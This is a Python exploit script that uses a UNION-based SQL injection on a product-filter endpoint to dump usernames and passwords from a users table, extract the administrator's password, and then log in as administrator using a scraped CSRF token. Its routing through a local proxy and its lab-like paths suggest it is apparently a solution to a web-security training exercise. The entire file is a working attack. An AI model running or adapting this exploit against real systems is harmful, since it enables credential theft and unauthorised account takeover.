import requests
import sys
import urllib3
import urllib
from bs4 import BeautifulSoup
import re
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies={'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}

def get_csrf_token(s,url):
	r=s.get(url,verify=False,proxies=proxies)
	soup=BeautifulSoup(r.text,'html.parser')
	csrf=soup.find("input",{"name":"csrf"})['value']
	print(csrf)
	return csrf

def sqli_union_retrieve_data(s,url):
	path="/filter?category=Lifestyle"
	payload="' union select NULL, username || '*' || password from users-- -"
	payload_enc=urllib.parse.quote(payload)
	print(payload_enc)
	r=s.get(url+path+payload_enc,verify=False,proxies=proxies)
	print(r.text)
	soup=BeautifulSoup(r.text,'html.parser')
	password=soup.find(string=re.compile(r".*administrator.*")).split('*')[1]
	if password:
		print(f"[+] Congratulations Sqli payload was successful and the password is {password}")
		return password
	else:
		print("[+] Payload was not successful")

def sqli_login(s,url):
	login_url=url+'/login'
	password=sqli_union_retrieve_data(s,url)
	print(login_url)
	csrf=get_csrf_token(s,login_url)
	data={'csrf':csrf,'username':'administrator','password':password}
	r=s.post(login_url,data=data,verify=False,proxies=proxies)
	print(r.text)
	if "Log out" in r.text:
		print("[+] Congratulations login was successful")
	else:
		print("[-] Failed login was not successful")
if __name__ == "__main__":
	if len(sys.argv) != 2:
		print(f"[-] Usage python3 {sys.argv} https://vlunerablewebsite.com")
		sys.exit(-1)
	url=sys.argv[1].rstrip("/")
	s=requests.Session()
	sqli_login(s,url)
